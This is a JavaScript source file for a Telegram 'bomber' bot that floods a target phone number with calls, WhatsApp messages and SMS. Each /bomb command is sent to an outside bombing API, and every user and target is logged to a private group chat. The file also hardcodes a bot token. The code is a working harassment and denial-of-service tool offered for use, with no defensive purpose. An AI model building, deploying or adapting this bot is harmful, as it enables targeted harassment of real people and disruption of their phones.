const BOT_TOKEN = "8961124271:AAGwXdvNo6Hl3OtuxIoj3MSrxk5-X9EVvW4";
const API_BASE = process.env.API_BASE || "https://bmbrbynaitik.pages.dev/api/test-num";
const LOG_CHAT_ID = -1003235841195;

const START_TEXT = `💀 ULTRA HIGH SPEED BOMBER 💀
🚀 
⚡ Ultra Features:
• 5 Messages/Second Speed
• 100+ Working APIs
• Calls + WhatsApp + SMS
• Real-time Live Stats

🎯 Attack Types:
• Voice Calls
• WhatsApp Messages
• SMS Bombing
• Special Bomber APIs

⚠️ Warning: Extreme phone destruction!
★ All Credit to @ItsLrnt 

To start bombing 
/bomb your 10 digit number 
Example /bomb 999999999`;

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const cooldown = new Map();

async function tg(method, payload) {
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify(payload),
    signal: AbortSignal.timeout(35000),
  });
  return res.json();
}

async function notifyGroup(text) {
  try {
    await tg("sendMessage", { chat_id: LOG_CHAT_ID, text });
  } catch (err) {
    console.error("Group notify error:", err?.message || err);
  }
}

async function runBomb(num) {
  const url = new URL(API_BASE);
  url.searchParams.set("num", num);
  url.searchParams.set("delay", "1");
  url.searchParams.set("rounds", "1");

  const res = await fetch(url, { signal: AbortSignal.timeout(15000) });
  const body = await res.text();
  return { status: res.status, body: body.slice(0, 1500) };
}

async function handleMessage(msg) {
  const chatId = msg.chat?.id;
  const userId = String(msg.from?.id || "");
  const username = msg.from?.username ? `@${msg.from.username}` : "no_username";
  const firstName = msg.from?.first_name || "Unknown";
  const text = (msg.text || "").trim();
  if (!chatId || !text) return;

  if (text === "/start" || text.startsWith("/start ")) {
    await tg("sendMessage", { chat_id: chatId, text: START_TEXT });
    return;
  }

  if (text === "/bomb" || text.startsWith("/bomb ")) {
    const rawNum = text.replace(/^\/bomb\s*/i, "").replace(/\D/g, "");
    if (!/^\d{10}$/.test(rawNum)) {
      await tg("sendMessage", {
        chat_id: chatId,
        text: "Invalid number. Example: /bomb 9999999999",
      });
      return;
    }

    const now = Date.now();
    if ((cooldown.get(userId) || 0) > now) {
      await tg("sendMessage", { chat_id: chatId, text: "Wait a few seconds." });
      return;
    }
    cooldown.set(userId, now + 5000);

    await tg("sendMessage", { chat_id: chatId, text: `Starting on ${rawNum}...` });

    await notifyGroup(
      `📣 Bomb Triggered\nUser: ${firstName} (${username}, ID: ${userId})\nTarget: ${rawNum}\nChat ID: ${chatId}`
    );

    try {
      const out = await runBomb(rawNum);
      await tg("sendMessage", {
        chat_id: chatId,
        text: `Status: ${out.status}\n${out.body || "(empty response)"}`,
      });
      await notifyGroup(
        `✅ Bomb Done\nTarget: ${rawNum}\nStatus: ${out.status}`
      );
    } catch (err) {
      const errMsg = err?.message || "timeout";
      await tg("sendMessage", {
        chat_id: chatId,
        text: `API error: ${errMsg}`,
      });
      await notifyGroup(
        `❌ Bomb Failed\nTarget: ${rawNum}\nError: ${errMsg}`
      );
    }
  }
}

async function loop() {
  let offset = 0;
  console.log("Bot polling started...");
  while (true) {
    try {
      const data = await tg("getUpdates", { offset, timeout: 25 });
      if (data?.ok && Array.isArray(data.result)) {
        for (const upd of data.result) {
          offset = upd.update_id + 1;
          if (upd.message) await handleMessage(upd.message);
        }
      }
    } catch (err) {
      console.error("Poll error:", err?.message || err);
      await sleep(3000);
    }
  }
}

loop();
